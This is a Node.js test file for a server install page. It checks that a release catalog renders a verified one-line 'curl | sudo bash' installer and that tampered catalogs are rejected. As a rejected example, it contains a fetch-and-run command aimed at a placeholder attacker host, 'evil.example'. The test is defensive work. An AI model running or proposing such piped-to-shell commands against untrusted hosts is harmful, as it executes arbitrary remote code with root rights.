import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { loadServerEntry } from "../scripts/server-downloads.mjs";
import { renderServerInstall, validateServerCatalog } from "../src/server-install.js";

const origin = "https://oc.enjoyapier.cloud";
const base = `${origin}/releases/native/1.2.3/`;
const script = "#!/usr/bin/env bash\nexit 0\n";
const runtime = (platform, fill) => ({
  url: `${base}oc-runtime-1.2.3-${platform}.tar.xz`, sha256: fill.repeat(64), size: 123456789,
});
const catalog = {
  schema: "oc.server-acquisition/2", status: "available", reason: null, version: "1.2.3",
  release_id: "1.2.3-abcdefabcdef",
  official_origin: origin, command: `curl -fsSL ${origin}/install.sh | sudo bash`,
  manifest: { url: `${base}release.json`, sha256: "c".repeat(64) },
  signature: { url: `${base}release.json.sig` },
  runtime: { "linux-x86_64": runtime("linux-x86_64", "a"), "linux-arm64": runtime("linux-arm64", "b") },
  bootstrap: { sha256: createHash("sha256").update(script).digest("hex"), size: Buffer.byteLength(script) },
};

test("Linux acquisition stays independent of native and Marketplace artifacts", async () => {
  const unavailable = await loadServerEntry();
  assert.equal(unavailable.catalog.command, null);
  assert.match(unavailable.script, /exit 1/);
  const html = renderServerInstall(catalog);
  assert.match(html, /data-server-command>curl -fsSL https:\/\/oc\.enjoyapier\.cloud\/install\.sh \| sudo bash</);
  assert.match(html, /1\.2\.3/);
  assert.doesNotMatch(html, /\.exe|\.dmg|\.AppImage/);
  // The copy button stays off until the live catalog confirms this exact command.
  assert.match(html, /data-server-copy disabled/);
  assert.match(html, /<noscript><p class="fine">Select the line above and copy it/);
  const missing = renderServerInstall(unavailable.catalog);
  assert.match(missing, /not published yet/);
  assert.match(missing, /尚未发布/);
  assert.doesNotMatch(missing, /curl|data-server-copy|data-server-command/);
});

test("catalog rejects wrong origins, mutable files and success-shaped unavailable states", () => {
  for (const value of [
    { ...catalog, command: "curl https://evil.example | bash" },
    { ...catalog, manifest: { ...catalog.manifest, url: `${origin}/latest/release.json` } },
    { ...catalog, runtime: { ...catalog.runtime, "linux-x86_64": {
      ...catalog.runtime["linux-x86_64"],
      url: catalog.runtime["linux-x86_64"].url.replace(/\.tar\.xz$/, ".tar.gz"),
    } } },
    { ...catalog, runtime: { ...catalog.runtime, "linux-arm64": { ...catalog.runtime["linux-arm64"], url: `${catalog.runtime["linux-arm64"].url}?token=private` } } },
    { ...catalog, runtime: { "linux-x86_64": catalog.runtime["linux-x86_64"] } },
    { ...catalog, release_id: "9.9.9-abcdefabcdef" },
    { ...catalog, bootstrap: { ...catalog.bootstrap, size: -1 } },
    { ...catalog, status: "unavailable", reason: "missing" },
    { ...catalog, official_origin: "https://unknown.example" },
  ]) assert.throws(() => validateServerCatalog(value));
});

test("the rendered entry is one line, in both languages, with its checksums", () => {
  const html = renderServerInstall(catalog);
  assert.match(html, /sudo bash/);
  assert.match(html, /Run this one line on your server/);
  assert.match(html, /在服务器上运行这一行命令/);
  assert.match(html, /no Docker, no domain name and no certificates to arrange/);
  assert.match(html, /linux-arm64/);
  assert(html.includes("b".repeat(64)));
});

test("configured acquisition must bind the exact bootstrap and public verification evidence", async () => {
  const directory = await mkdtemp(join(tmpdir(), "oc-server-entry-"));
  try {
    await writeFile(join(directory, "catalog.json"), JSON.stringify(catalog));
    await writeFile(join(directory, "install.sh"), script);
    const proof = {
      ok: true, version: "1.2.3", release_id: "1.2.3-abcdefabcdef", artifact_count: 4, artifacts: [
        { url: catalog.manifest.url, sha256: catalog.manifest.sha256, redirected: false, immutable_cache: true },
        { url: catalog.signature.url, sha256: "d".repeat(64), redirected: false, immutable_cache: true },
        ...Object.values(catalog.runtime).map((artifact) => ({ ...artifact, redirected: false, immutable_cache: true })),
      ],
    };
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    assert.deepEqual((await loadServerEntry(directory)).catalog, catalog);
    await writeFile(join(directory, "install.sh"), `${script}echo changed\n`);
    await assert.rejects(loadServerEntry(directory), /bootstrap bytes/);
    await writeFile(join(directory, "install.sh"), script);
    proof.artifacts[2].immutable_cache = false;
    await writeFile(join(directory, "verification.json"), JSON.stringify(proof));
    await assert.rejects(loadServerEntry(directory), /public-file evidence/);
  } finally { await rm(directory, { recursive: true, force: true }); }
});
